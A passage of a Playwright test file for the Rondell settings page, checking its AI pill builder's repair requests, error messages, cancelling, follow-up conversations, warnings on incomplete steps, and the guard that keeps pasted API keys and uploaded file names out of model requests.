  ok((await pills()).length === count + 1, "one click applies");
  await p.clock.runFor(5000);   // the Added toast (5 s) lies over the bar until it goes

  // Repair: one more request with the reply and its problems, "Fixing…" meanwhile
  const n0 = sent.length;
  await pause(p);   // held between the two replies, so "Fixing…" stays until it is seen
  await p.fill(".ag-in", "make a pill that needs fixing");
  await p.press(".ag-in", "Enter");
  await p.clock.runFor(REPLY);   // the first reply, with problems: the repair request goes out
  await p.waitForFunction(() => document.querySelector(".ag-bar.busy .sr-only") && document.querySelector(".ag-bar.busy .sr-only").textContent === "Fixing…", null, { polling: 50 });
  await p.clock.runFor(REPLY);
  await p.clock.resume();
  await p.waitForSelector(".ag-draft");
  await logged();
  ok(sent.length === n0 + 2 && sent[n0 + 1].message.startsWith(sent[n0].message + "\n\nYour last reply was:") && sent[n0 + 1].message.includes("teleport") && sent[n0 + 1].timeout <= 45000, "a repair request with the reply and its problems");
  ok(!(await p.isVisible(".ag-warn")) && (await p.textContent(".pill-panel .step-sum")).length > 0, "the fixed reply is shown, without warnings");
  ok(sent[n0 + 1].system.join() === sent[n0].system.join() && sent[n0 + 1].schema === sent[n0].schema, "same system prompt and schema, so the cache holds");
  await p.click(".ag-draft .ag-discard");
  await p.fill(".ag-in", "this is always broken");
  await p.press(".ag-in", "Enter");
  await p.clock.runFor(2 * REPLY);   // the reply and its repair's
  await p.waitForSelector(".ag-draft");
  await logged();
  ok(sent.length === n0 + 4 && (await p.textContent(".ag-draft")) === "DiscardApply", "only one repair; the better reply is kept, its warnings not said under the bar");
  await p.click(".ag-draft .ag-discard");

  // Errors: a short first line, then the provider's message with the HTTP status
  const say = async (t) => { await p.fill(".ag-in", t); await p.press(".ag-in", "Enter"); };
  // the reply waits on the page's clock until the status line is seen; hold: the clock stays still after it (a countdown)
  const fail = async (t, hold) => {
    await pause(p);
    await say(t);
    await p.waitForSelector(".ag-bar.busy");
    await p.clock.runFor(2 * REPLY);   // the reply, and a repair's when an empty one asks for it
    await p.waitForSelector(".ag-err");
    if (!hold) await p.clock.resume();
  };
  const errBtns = () => p.$$eval(".ag-err .btn", (l) => l.map((x) => x.textContent));
  const sentMore = (k) => poll(() => sent.length >= k, { every: 25, what: k + " agentBuild lines" });
  await say("simulate error 401 now");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-err");
  ok((await p.textContent(".ag-err-t")) === "Gemini didn't accept the key" && (await p.textContent(".ag-err-d")) === "HTTP 401 · API key not valid", "401 explained, with the whole message");
  ok((await errBtns()).join() === "Check key" && (await p.inputValue(".ag-in")) === "simulate error 401 now", "5. error: one button, the text back in the bar");
  ok((await p.$eval(".ag-err-d", (e) => [getComputedStyle(e).whiteSpace, getComputedStyle(e).webkitLineClamp].join())) === "normal,3", "the detail wraps to three lines at most");
  await p.click(".ag-err .btn"); await answerLeave(p);   // (the pill the risk check applied is held: Save)
  await p.waitForSelector(".prow[data-prov='google'].sel");
  ok(await p.isVisible("#modInsp .seg-b"), "Check key opens Models at the Google row, its key in the inspector");
  await p.click(".nav-b:has-text('Rings')");
  await p.waitForSelector(".ag-in");
  ok((await p.inputValue(".ag-in")) === "simulate error 401 now" && !(await p.$(".ag-err")), "and back on Rings the text is still in the bar");
  await fail("simulate error 400 key now");
  ok((await p.textContent(".ag-err-t")) === "Gemini didn't accept the key" && (await errBtns()).join() === "Check key", "400 invalid key: the same");
  // a rate limit: the button counts down and never sends by itself
  await fail("simulate rate minute now", true);   // the countdown moves only with fastForward
  ok((await p.textContent(".ag-err-t")) === "Too many requests" && (await p.isDisabled(".ag-retry")) && /^Try again in (29|30) s$/.test(await p.textContent(".ag-retry")), "rate limit: a disabled button counting down");
  await p.screenshot({ path: path.join(out, "agent-error.png") });
  const nRate = sent.length;
  await p.clock.fastForward(10000);
  ok(/^Try again in (19|20) s$/.test(await p.textContent(".ag-retry")), "it counts down");
  await p.clock.fastForward(21000);
  ok(!(await p.isDisabled(".ag-retry")) && (await p.textContent(".ag-retry")) === "Try again" && sent.length === nRate, "enabled at zero; nothing was sent meanwhile");
  await p.click(".ag-retry");
  ok(await sentMore(nRate + 1) && sent[nRate].message.includes("rate minute"), "Try again resends the same text");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-err");
  await say("translate to German");
  await p.clock.runFor(100);
  await logged();
  ok(sent.length === nRate + 1 && (await p.isDisabled(".ag-go")) && (await p.$eval(".ag-go", (e) => getComputedStyle(e).opacity)) === "0.4", "while it counts down, Build (at 40 %) and Enter wait too");
  await p.clock.fastForward(31000);
  ok(!(await p.isDisabled(".ag-go")), "and Build is back at zero");
  await p.clock.resume();
  for (const [t, title, btn] of [["simulate quota day now", "Today's Gemini limit is used up", ""], ["simulate offline now", "Can't reach Gemini", "Try again"],
    ["simulate blocked now", "Gemini wouldn't build this", ""], ["simulate region now", "Gemini isn't available in your region", ""],
    ["simulate cut off now", "Couldn't build that", "Try again"], ["simulate empty now", "Couldn't build that", "Try again"]]) {
    await fail(t);
    ok((await p.textContent(".ag-err-t")) === title && (await errBtns()).join() === btn && (await p.inputValue(".ag-in")) === t, `error "${t}": ${title}, button "${btn}"`);
  }
  await fail("simulate quota day now");
  ok(/^Back at \d\d:\d\d$/.test(await p.textContent(".ag-err-d")), "the day's quota says when it is back");
  // no reply at all: the page gives up after the call's time and the slack
  const ringNow = await pills();
  await say("simulate silent mode now");
  await p.waitForSelector(".pill-panel.editor .ag-bar.busy");
  await p.clock.fastForward(61000);
  await p.waitForSelector(".ag-err");
  ok((await p.textContent(".ag-err-t")) === "No answer from Rondell" && (await errBtns()).join() === "Try again", "no reply: the page stops waiting");
  ok(!(await p.isVisible(".pill-panel.editor")) && (await pills()).join() === ringNow.join(), "a failed create: its empty pill goes, the ring again with the error");
  // a key in the request: not sent, no button
  const nKey = sent.length;
  await say("use sk-ant-api03-abcdefghijklmnopqrstuvwx in it");
  await p.waitForSelector(".ag-err");
  await p.clock.runFor(700);
  await logged();
  ok((await p.textContent(".ag-err-t")) === "Remove the key first" && (await errBtns()).length === 0 && sent.length === nKey && (await p.inputValue(".ag-in")).includes("sk-ant"), "a key in the text is never sent");
  await p.fill(".ag-in", "");

  // Escape cancels a build, with focus in the bar or not, and never closes the open pill; the text stays
  const ringIdle = await pills();
  await say("silent first try");
  await p.waitForSelector(".ag-bar.busy");
  ok((await p.isVisible(".pill-panel.editor")) && (await p.inputValue("#pillName")) === "", "building a new pill: the editor is on its empty draft");
  await p.press(".ag-in", "Escape");
  await p.waitForSelector(".ag-bar.busy", { state: "detached" });
  ok((await p.inputValue(".ag-in")) === "silent first try" && !(await p.$(".ag-err")) && !(await p.$(".ag-draft")), "Escape cancels; the text stays");
  ok(!(await p.isVisible(".pill-panel.editor")) && (await pills()).join() === ringIdle.join() && (await p.inputValue(".ag-in")) === "silent first try", "cancel: the empty pill goes, the ring again");
  await p.press(".ag-in", "Enter");
  await p.waitForSelector(".ag-bar.busy");
  await p.evaluate(() => document.activeElement.blur());
  await p.keyboard.press("Escape");
  await p.waitForSelector(".ag-bar.busy", { state: "detached" });
  ok((await p.inputValue(".ag-in")) === "silent first try", "also with focus outside the bar");
  // the bar's Cancel cancels too
  await p.press(".ag-in", "Enter");
  await p.click(".ag-bar.busy .ag-go");
  await p.waitForSelector(".ag-bar.busy", { state: "detached" });
  ok((await p.inputValue(".ag-in")) === "silent first try" && !(await p.isVisible(".pill-panel.editor")) && (await pills()).join() === ringIdle.join(), "the bar's Cancel cancels, the empty pill goes");
  await p.fill(".ag-in", "");
  await p.click(".rpill:has-text('Improve')");
  // in the editor, the bar stays where it was while it builds: no row above or below it
  const barAt = () => p.$eval(".ed-agent .ag-bar", (e) => { const r = e.getBoundingClientRect(); return [r.top, r.bottom].join(); });
  const idleAt = await barAt();
  await say("silent change it");
  await p.waitForSelector(".ag-bar.busy");
  ok((await barAt()) === idleAt && (await p.$$(".ed-agent > *")).length === 1, "busy: the bar's top and bottom don't move, nothing joins it: " + idleAt + " vs " + (await barAt()));
  await p.press(".ag-in", "Escape");
  await p.waitForSelector(".ag-bar.busy", { state: "detached" });
  ok((await p.inputValue(".ag-in")) === "silent change it" && (await p.isVisible("#pillName")), "in an open pill: Escape cancels the build, the pill stays open");
  await p.fill(".ag-in", "");
  await p.click(".ed-back");
  // another ring while building: the empty pill asks to be discarded first, then goes; the text is kept
  await say("silent switch rings");
  await p.waitForSelector(".ag-bar.busy");
  await p.click(".nav-rings .nav-ring:not(.on)");
  await p.waitForSelector(draftModal);
  await p.click(`${draftModal} .modal-foot .btn:text-is("Discard")`);
  await p.waitForFunction(() => !document.querySelector(".pill-panel.editor"));
  ok((await p.inputValue(".ag-in")) === "silent switch rings" && !(await p.$(".ag-bar.busy")), "switching ring while building keeps the typed text in the bar");
  await p.click(".nav-rings .nav-ring:has-text('Text')");
  ok((await pills()).join() === ringIdle.join(), "and leaves no pill in the ring");
  await p.fill(".ag-in", "");

  // Follow-ups keep the conversation; Discard ends it
  if (await p.isVisible(".ed-back")) await p.click(".ed-back");
  await p.fill(".ag-in", "translate to German");
  await p.press(".ag-in", "Enter");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-draft");
  ok((await p.inputValue("#pillName")) === "To German" && (await p.getAttribute(".ag-in", "placeholder")) === "Refine it…", "a first version");
  await p.fill(".ag-in", "use Sonnet instead");
  await p.press(".ag-in", "Enter");
  await p.clock.runFor(REPLY);
  await p.waitForFunction(() => document.querySelector(".ag-draft") && document.querySelector(".pill-panel .step-sum").textContent.includes("Sonnet"));
  ok(sent[sent.length - 1].message.startsWith("Earlier in this conversation:\nUser: translate to German\nYou: {"), "the follow-up carries the conversation");
  ok(!(await saved()).includes("To German") && !(await p.$(".ed-acts")), "still a draft");
  await p.click(".ag-draft .ag-discard");
  ok(!(await p.isVisible(".ag-draft")) && (await p.getAttribute(".ag-in", "placeholder")) === "Describe a new pill…", "Discard starts over");

  // A question back, then an invalid reply
  await p.fill(".ag-in", "hmm");
  await p.press(".ag-in", "Enter");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-q");
  ok((await p.textContent(".ag-q")).includes("What should the pill do"), "the model can ask");
  await p.fill(".ag-in", "nonsense please");
  await p.press(".ag-in", "Enter");
  await p.clock.runFor(2 * REPLY);   // the reply and its repair's
  await p.waitForSelector(".ag-err");
  ok((await p.textContent(".ag-err-t")) === "Couldn't build that" && (await p.textContent(".ag-err-d")).includes("wasn't a pill"), "an invalid reply shows an error with the parser's reason");
  ok((await p.inputValue(".ag-in")) === "nonsense please", "and gives the request back");
  await logged();
  ok(sent.at(-1).system[1].includes('No open pill: use "create".'),"the answer to a create's question still creates: the empty pill isn't an open pill");
  // 3. Question: the answer failed, so the question is back (over the empty draft); Discard ends it; Build anyway answers it
  ok((await p.isVisible(".ag-q")) && (await p.textContent(".ag-q-t")).includes("What should the pill do") && (await p.inputValue("#pillName")) === "", "3. a failed answer brings the question back, the empty draft still open");
  await p.click(".ag-q .ag-discard");
  ok(!(await p.isVisible(".ag-q")) && (await p.getAttribute(".ag-in", "placeholder")) === "Describe a new pill…", "Discard ends the question");
  ok(!(await p.isVisible(".pill-panel.editor")) && (await pills()).filter((x) => x === "Translate").length === 1 && (await pills()).join() === ringIdle.join(), "the question's Discard leaves no pill in the ring");
  await say("hmm");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-q");
  ok((await p.textContent(".ag-q .ag-guess")) === "Build anyway" && (await p.textContent(".ag-q .ag-discard")) === "Discard", "the question has Build anyway and Discard");
  await p.screenshot({ path: path.join(out, "agent-question.png") });
  await p.click(".ag-guess");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-draft");
  ok(sent.at(-1).message.endsWith("Now the user says: Use your best guess.") && (await p.isVisible(".ag-draft")), "Build anyway answers \"Use your best guess.\"");
  await p.click(".ag-draft .ag-discard");
  await say("hmm");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-q");
  await fail("offline, then");
  ok((await p.textContent(".ag-err-t")) === "Can't reach Gemini" && (await p.isVisible(".ag-q")) && (await p.inputValue(".ag-in")) === "offline, then", "the question stays after a failed answer");
  await p.click(".ag-q .ag-discard");
  await p.fill(".ag-in", "");

  // 4. What a step lacks (Agent.lacks, the editor's problemsOf): a subtle warning rim on its card, a notice under the field
  // it is about in its pane, in any pill; the builder says nothing about it
  const WARN = "0.941177 0.788235 0.529412 / 0.45";   // settings.css --warn at 45 % (color-mix), as .input.warn
  const rims = () => p.$$eval(".pill-panel.editor .step", (l) => l.map((c) => ({ fill: c.classList.contains("fill"), rim: getComputedStyle(c.querySelector(".step-head")).boxShadow })));
  const notice = async (i) => { await p.click(`.pill-panel.editor .step >> nth=${i} >> .step-main`); return (await needs()).join("|"); };
  // where each notice sits: the label of the field it is under ("" under Takes' heading)
  const noticeAt = () => p.$$eval(".insp .df-need:not([hidden])", (l) => l.map((n) => { const f = n.closest(".field, .in-row"); return f ? (f.querySelector(":scope > label, :scope > .in-l") || {}).textContent : ""; }));
  await say("record it for me");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-draft");
  let rr = await rims();
  ok(rr.map((x) => x.fill).join() === "false,true" && rr[1].rim.includes(WARN) && !rr[0].rim.includes("0.941177 0.788235"), "4. the Replay with nothing recorded has the warning rim, the website not: " + JSON.stringify(rr));
  ok((await notice(1)) === "Nothing recorded yet" && (await noticeAt()).join() === "Record" && (await p.textContent(".ag-draft")) === "DiscardApply", "its pane says so under Record; under the bar only Discard and Apply");
  await p.click(".ag-apply");
  ok((await rims())[1].fill && !(await p.isVisible(".ag-draft")), "one click applies (no second click for acting on the PC); the step still to record keeps its rim");
  await p.click(".ed-back");
  await answerLeave(p);
  // a part no step does: the builder adds an API call and writes nothing in it
  await p.clock.runFor(6000);   // (the Added toast goes)
  await say("post the selection to our slack channel");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-draft");
  rr = await rims();
  const box = await p.$eval(".ag-join", (b) => ({ rim: getComputedStyle(b).boxShadow, kids: [...b.children].map((k) => k.classList[0]).join(), text: b.querySelector(".ag-draft").textContent }));
  const api0 = await p.evaluate(() => pillById(S.pillId).steps[0]);
  ok((await p.textContent(".pill-panel .step-sum")) === "API call" && api0.url === "https://" && !api0.headers && !api0.body && rr[0].fill && rr[0].rim.includes(WARN), "an empty API call opens with the warning rim: " + JSON.stringify(api0));
  ok(!box.rim.includes("0.941177 0.788235") && box.kids === "ag-bar,ag-draft" && box.text === "DiscardApply" && !(await saved()).includes("slack"), "the bar and Discard, Apply on one surface, no risk text, no warning rim; nothing saved: " + JSON.stringify(box));
  ok((await notice(0)) === "No web address" && (await noticeAt()).join() === "Web address", "picked, the notice is under Web address");
  const picked = await p.$eval(".pill-panel.editor .step", (c) => ({ open: c.dataset.open, rim: getComputedStyle(c.querySelector(".step-head")).boxShadow }));
  ok(picked.open === "true" && picked.rim.includes("rgba(255, 255, 255, 0.3)") && !picked.rim.includes("0.941177 0.788235"), "picked, it reads as selected: the --line-hi rim: " + JSON.stringify(picked));
  // the card shows no warning text: a 16 px warning glyph at its right, the problems its label and tooltip
  const glyph = await p.$eval(".pill-panel.editor .step .step-sum", (e) => { const w = e.querySelector(".step-warn"), r = w && w.querySelector("svg").getBoundingClientRect();
    return { text: e.textContent, label: w && w.getAttribute("aria-label"), title: w && w.title, role: w && w.getAttribute("role"), w: r && Math.round(r.width), color: w && getComputedStyle(w).color, last: e.lastElementChild === w, tokens: e.querySelectorAll(".token, .warn").length }; });
  ok(glyph.text === "API call" && glyph.label === "No web address" && glyph.title === glyph.label && glyph.role === "img" && glyph.w === 16 && glyph.color === "rgb(240, 201, 135)" && glyph.last && !glyph.tokens,
    "the card: only a 16 px --warn glyph at the right, labelled with the problem: " + JSON.stringify(glyph));
  await p.mouse.move(5, 5);
  await p.screenshot({ path: path.join(out, "agent-gap-card.png") });
  // the user fills it in with a key not saved yet, in Headers (under More options): the notice goes under Headers, More
  // options opens by itself when the step is picked, closed it carries the warning glyph; Add key goes to Models
  await p.evaluate(() => { Object.assign(pillById(S.pillId).steps[0], { method: "POST", url: "https://slack.com/api/chat.postMessage", headers: "Content-Type: application/json\nAuthorization: Bearer {key.slack}", body: "{\"channel\":\"\",\"text\":\"{selection}\"}" }); changed(); renderPage(); });
  ok((await notice(0)) === "No key named slack" && (await noticeAt()).join() === "Headers" && (await p.getAttribute(".insp .more-b", "aria-expanded")) === "true", "the key's notice is under Headers, More options opened by itself");
  const field = await p.$eval(".insp .field:has(> .df-need:not([hidden]))", (f) => ({ rim: getComputedStyle(f.querySelector(".tpl-edit")).boxShadow, btn: [...f.querySelectorAll(".df-fix .btn")].map((b) => b.textContent).join() }));
  ok(field.rim.includes(WARN) && field.btn === "Add key", "the field's rim turns warn; the notice's button is Add key: " + JSON.stringify(field));
  ok(!(await p.textContent(".insp .df-hd")).includes("No key"), "nothing at Takes' heading");
  await p.mouse.move(5, 5);
  await p.$eval(".insp", (e) => { e.scrollTop = e.scrollHeight; });
  await p.screenshot({ path: path.join(out, "agent-notice-field.png") });
  await p.click(".insp .more-b");
  ok((await p.isVisible(".insp .more-b .more-w")) && !(await p.isVisible(".insp .df-need:not([hidden])")), "closed by hand, More options carries the warning glyph");
  await p.mouse.move(5, 5);
  await p.screenshot({ path: path.join(out, "agent-notice-more.png") });
  await p.click(".insp .more-b");
  ok(!(await p.isVisible(".insp .more-b .more-w")), "open again, no glyph");
  await p.click(".ag-draft .ag-discard");
  // a program to pick: the notice and the rim go once it is filled in
  await say("download this youtube video");
  await p.clock.runFor(REPLY);
  await p.waitForSelector(".ag-draft");
  ok((await rims())[0].fill && (await p.textContent(".pill-panel .step-sum")).startsWith("Run a program") && (await notice(0)) === "No program chosen" && (await noticeAt()).join() === "Program or file",
    "an unfilled Run a program: the rim, and No program chosen under Program or file");
  await p.evaluate(() => { pillById(S.pillId).steps[0].command = "yt-dlp.exe"; editorHooks.sums(); changed(); });
  rr = await rims();
  ok(!rr[0].fill && !rr[0].rim.includes("0.941177 0.788235") && !(await saved()).includes("yt-dlp"), "filled in, the rim is gone; still a draft, so nothing saved: " + JSON.stringify(rr));
  await p.click(".ag-draft .ag-discard");
  // any step type that lacks something, in a saved pill: the card's rim and token, the pane's notice, from the one check
  await p.click(".rpill:has-text('Improve')");
  const LACKING = [[{ type: "open", url: "https://" }, "No web address"], [{ type: "api", method: "GET", url: "https://x.test", headers: "Authorization:" }, "No value for Authorization"],
    [{ type: "keys", keys: "" }, "No keys yet"], [{ type: "readfile", file: "" }, "No file chosen"], [{ type: "set", name: "", value: "" }, "No name"],
    [{ type: "transform", op: "", text: "{selection}" }, "No change chosen"], [{ type: "if", source: "selection", test: "contains", values: [] }, "No words"],
    [{ type: "ask", options: [] }, "No choices"], [{ type: "window", action: "focus", target: "app", app: "" }, "No app chosen"]];
  await p.evaluate((l) => { const pl = pillById(S.pillId); pl.steps = l.map(([st]) => st); changed(); renderPage(); }, LACKING);
  rr = await rims();
  ok(rr.length === LACKING.length && rr.every((x) => x.fill && x.rim.includes(WARN)), "every step that lacks something has the rim: " + JSON.stringify(rr.map((x) => x.fill)));
  const cardTok = await p.$$eval(".pill-panel.editor .step .step-sum", (l) => l.map((x) => [x.querySelectorAll(".warn, .token").length, (x.querySelector(".step-warn") || {}).ariaLabel]));
  ok(cardTok.every(([n]) => !n) && cardTok.map(([, m]) => m).join("|") === LACKING.map(([, m]) => m).join("|"), "each card: no warning text, its glyph labelled with what it lacks: " + JSON.stringify(cardTok));
  for (let i = 0; i < LACKING.length; i++) ok((await notice(i)) === LACKING[i][1], `${LACKING[i][0].type}: its pane's notice is "${LACKING[i][1]}"`);
  await p.click(".ed-pill");
  await p.mouse.move(5, 5);
  await p.evaluate(() => { const pl = pillById(S.pillId); pl.steps = pl.steps.slice(0, 2); changed(); renderPage(); });
  await p.screenshot({ path: path.join(out, "agent-gap-cards.png") });
  // a step with two problems: each under its own field; its glyph's label has both
  await p.evaluate(() => { const pl = pillById(S.pillId); pl.steps = [{ type: "api", method: "GET", url: "https://", headers: "Authorization:" }]; changed(); renderPage(); });
  await p.click(".pill-panel.editor .step .step-main");
  const both = await needs();
  ok(both.join("|") === "No web address|No value for Authorization" && (await noticeAt()).join() === "Web address,Headers" && (await p.getAttribute(".pill-panel.editor .step .step-warn", "aria-label")) === "No web address\nNo value for Authorization", "every problem under its field: " + both.join("|"));
  await p.mouse.move(5, 5);
  await p.screenshot({ path: path.join(out, "agent-gap-two.png") });
  await p.click(".ed-back");
  await answerLeave(p, "Don't save");
  // an edit as a draft: injected replies (a "silent" request never gets one from the mock host)
  const reply = async (text, reply) => {
    const k = sent.length;
    await say(text);
    await p.waitForSelector(".ag-bar.busy");
    await sentMore(k + 1);
    await p.evaluate(([id, t]) => window.settingsHost({ op: "agentBuilt", id, text: t, error: "" }), [sent.at(-1).id, JSON.stringify(reply(sent.at(-1)))]);
    await p.waitForSelector(".ag-draft");
  };
  const openPillOf = (req) => JSON.parse(req.system[1].split("Open pill (JSON):\n")[1].split("\n")[0]);
  await p.click(".rpill:has-text('Improve')");
  const showIf = () => p.evaluate(() => JSON.stringify(pillById(S.pillId).showIf || null));
  await reply("silent only for links", (req) => ({ action: "edit", pill: { ...openPillOf(req), showIf: { test: "link" } } }));
  ok((await showIf()) === '{"test":"link"}' && !(await saved()).includes('"showIf":{"test":"link"}'), "a look change shows in the draft, not saved");
  await p.click(".ag-draft .ag-discard");
  ok((await showIf()) === "null", "Discard puts the look back");
  await p.click(".ed-back");

  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  // 4. A new pill on a full ring: the draft says it isn't in the ring; Apply offers the library, one toast
  const DEF = withOldRings(JSON.parse(fs.readFileSync(path.join(__dirname, "..", "Rondell.defaults.json"), "utf8").replace(/^﻿/, "")));
  const text = DEF.rings.find((r) => r.id === "text");
  const SLOTS = ["top", "top-right", "right", "bottom-right", "bottom", "bottom-left", "left", "top-left", "ninth", "tenth"];
  while (text.pills.length < 10) text.pills.push(Object.assign(JSON.parse(JSON.stringify(text.pills[0])), { id: "pad" + text.pills.length, label: "Pad " + text.pills.length }));
  text.pills.forEach((x, i) => { x.slot = SLOTS[i]; });
  DEF.providers.google = { keySource: "env", env: "GEMINI_API_KEY", key: "" };
  const p3 = await browser.newPage({ viewport: { width: 1200, height: 900 } });
  p3.on("pageerror", (e) => errors.push(e.message));
  await p3.addInitScript((s) => { window.rondellMock = { settings: s }; }, DEF);
  await p3.clock.install();
  await p3.goto(page);
  await p3.waitForSelector(".nav-rings");
  await p3.click(".nav-rings .nav-ring:has-text('Text')");
  await p3.fill(".ag-in", "translate to German");
  await p3.press(".ag-in", "Enter");
  await p3.clock.runFor(REPLY);
  await p3.waitForSelector(".ag-draft");
  ok((await p3.textContent(".fs-ring")).includes("not in the ring"), "a new pill's draft on a full ring says it isn't in the ring");
  await p3.click(".ag-apply");
  await p3.clock.runFor(100);
  await p3.click(".modal-foot .btn:has-text('Save to library')");
  await p3.clock.runFor(300);
  const toasts = await p3.$$eval(".toast", (l) => l.map((x) => x.textContent));
  ok(toasts.length === 1 && toasts[0].startsWith("Saved “To German” to the library: the ring is full"), "Apply on a full ring saves it to the library (tests/full-ring.test.js has the rest): " + JSON.stringify(toasts));
  await p3.close();

  // No Google key: Build says so in one line, with the way to Models; the text stays
  const p4 = await browser.newPage({ viewport: { width: 1200, height: 900 } });
  const sent4 = [];
  p4.on("pageerror", (e) => errors.push(e.message));
  p4.on("console", async (m) => { if (m.text().startsWith("[mock host] agentBuild")) sent4.push(await m.args()[1].jsonValue()); });
  await p4.clock.install();
  await p4.goto(page + "&mock=nokey");
  await p4.waitForSelector(".nav-rings");
  await p4.click(".nav-rings .nav-ring:has-text('Text')");
  await p4.waitForSelector(".ag-in");
  const ring4 = await p4.$$eval(".rpill", (b) => b.map((x) => x.textContent.trim()).join());
  ok((await p4.textContent(".agent")) === "Build", "no key, nothing pressed: the bar says nothing about it");
  await p4.fill(".ag-in", "translate to German");
  await p4.press(".ag-in", "Enter");
  await p4.clock.runFor(REPLY);
  await p4.waitForSelector(".ag-err");
  await poll(() => sent4.length, { what: "the agentBuild line" });
  ok(sent4[0].preset.provider === "google" && (await p4.textContent(".ag-err")) === "Add a Gemini keyAdd key" && !(await p4.$(".ag-err-d")), "no key: one line and its button: " + await p4.textContent(".ag-err"));
  ok((await p4.inputValue(".ag-in")) === "translate to German" && !(await p4.isDisabled(".ag-go")) && !(await p4.isVisible(".pill-panel.editor")) && (await p4.$$eval(".rpill", (b) => b.map((x) => x.textContent.trim()).join())) === ring4, "the text stays in the bar, Build can be pressed again, no empty pill is left");
  await p4.focus(".ag-in");
  const order4 = [];
  for (let k = 0; k < 4; k++) { await p4.keyboard.press("Tab"); order4.push(await p4.evaluate(() => document.activeElement.textContent)); }
  ok(order4.includes("Add key"), "Tab reaches Add key: " + order4.join("|"));
  await p4.focus(".ag-in");
  await p4.screenshot({ path: path.join(out, "agent-nokey.png") });
  await p4.click(".ag-err .ag-fix");
  await p4.waitForSelector(".prow[data-prov='google'].sel");
  ok(await p4.isVisible("#modInsp .seg-b"), "Add key opens Models at the Google row");
  await p4.close();

  // No request of a conversation holds an uploaded icon's file name: not the open pill's, nor another pill's or ring's
  const upS = JSON.parse(JSON.stringify(DEF)), upRing = upS.rings.find((r) => r.id === "text");
  upRing.pills.find((x) => x.id === "sel_improve").icon = "file:Private Scan One.png";
  upRing.pills.find((x) => x.id !== "sel_improve").icon = "file:Private Scan Two.png";
  upS.rings.find((r) => r.id !== "text" && r.pills.length).pills[0].icon = "file:Private Scan Three.png";
  const pU = await browser.newPage({ viewport: { width: 1200, height: 900 } });
  const sentU = [];
  pU.on("pageerror", (e) => errors.push(e.message));
  pU.on("console", async (m) => { if (m.text().startsWith("[mock host] agentBuild")) sentU.push(await m.args()[1].jsonValue()); });
  await pU.addInitScript((s) => { window.rondellMock = { settings: s }; }, upS);
  await pU.clock.install();
  await pU.goto(page);
  await pU.waitForSelector(".nav-rings");
  await pU.click(".nav-rings .nav-ring:has-text('Text')");
  await pU.evaluate(() => openPill("sel_improve"));
  const upPill = () => pU.evaluate(() => { const x = curRing().pills.find((y) => y.id === "sel_improve"); return { label: x.label, icon: x.icon }; });
  let upTurn = 0;
  for (const say of ["rename it to Mine", "rename it to Ours"]) {
    await pU.fill(".ag-in", say);
    await pU.press(".ag-in", "Enter");
    upTurn++;
    await poll(() => sentU.length >= upTurn, { what: "the build's agentBuild line" });
    await pU.clock.runFor(REPLY);
    await pU.waitForFunction(() => !AG.busy);
    ok((await upPill()).icon === "file:Private Scan One.png", "the draft keeps the uploaded icon, turn " + upTurn + ": " + JSON.stringify(await upPill()));
  }
  ok(sentU.length === 2 && !JSON.stringify(sentU).includes("Private Scan"), "the file names are in no request: system, schema or history");
  ok(/^Open pill \(JSON\):\n.*"icon":"uploaded icon"/m.test(sentU[1].system[1]) && /^You: .*"icon":"uploaded icon"/m.test(sentU[1].message), "the follow-up has the stand-in, in the open pill and the history");
  await pU.click(".ag-apply");
  await pU.clock.runFor(100);
  const upDone = await upPill();
  ok(upDone.label === "Ours" && upDone.icon === "file:Private Scan One.png", "Apply keeps the edit and the uploaded icon: " + JSON.stringify(upDone));
  await pU.close();

  // Build saves a pending change first (a key pasted a moment ago)
  const p5 = await browser.newPage({ viewport: { width: 1200, height: 900 } });
  const ops = [];
  p5.on("pageerror", (e) => errors.push(e.message));
  p5.on("console", (m) => { const t = m.text(); if (t.startsWith("[mock host] save")) ops.push("save"); if (t.startsWith("[mock host] agentBuild")) ops.push("agentBuild"); });
  // (a ring's or pill's edit is held, never saved by Build: the pending change is a key, its 400 ms wait held on the clock)
  await p5.clock.install();
  await p5.goto(page + "&page=models");
  await p5.waitForSelector(".prow");
  await p5.click(".prow:has-text('Anthropic')");
  await p5.click("#modInsp .seg-b:has-text('Paste')");
  await pause(p5);
  await p5.fill("#modInsp input[type=password]", "sk-ant-NEW");
  await p5.click("#nav .nav-b:has-text('Rings')");
  await p5.click(".nav-rings .nav-ring:has-text('Text')");
  await p5.fill(".ag-in", "silent save check");
  await p5.press(".ag-in", "Enter");
  await p5.waitForSelector(".ag-bar.busy");
  await poll(() => ops.includes("agentBuild"), { what: "the agentBuild line" });
  ok(ops.slice(-2).join() === "save,agentBuild", "Build saves a pending change before Rondell is asked: " + ops.join());
  await p5.close();

  // A draft builds in: a new pill's cards land top-down (rising, later ones later), an edit's only the steps it brought or
  // changed, never again on another paint; #still=1 none; reduced motion only fades. Every element.animate call is logged.
  const landPage = async (url, calm = false) => {
    const q = await browser.newPage({ viewport: { width: 1200, height: 900 } });
    q.on("pageerror", (e) => errors.push(e.message));
    await q.addInitScript((s) => {
      window.rondellMock = { settings: s };
      const a = Element.prototype.animate;
      window.__an = [];
      Element.prototype.animate = function (f, o) { window.__an.push({ el: this, frames: f, delay: (o && o.delay) || 0, duration: o && o.duration }); return a.call(this, f, o); };
    }, calm ? { ...S1, reduceMotion: true } : S1);
    await q.goto(url);
    await q.waitForSelector(".nav-rings");
    await q.click(".nav-rings .nav-ring:has-text('Text')");
    return q;
  };
  // the cards' landings: [card index in the editor, its delay, rises]
  const landed = (q) => q.evaluate(() => {
    const heads = [...document.querySelectorAll(".pill-panel .step-head")];
    return window.__an.filter((x) => heads.includes(x.el) && x.frames[0].opacity === 0 && x.frames.at(-1).opacity === 1)
      .map((x) => [heads.indexOf(x.el), x.delay, x.frames.some((f) => /translateY/.test(f.transform || ""))]);
  });
  // (the reply comes 600 ms after the ask: a busy PC may look only once the bar is idle again, so the page keeps that it was busy)
  const build = async (q, text) => {
    await q.evaluate(() => {
      window.__an.length = 0;
      window.__wasBusy = false;
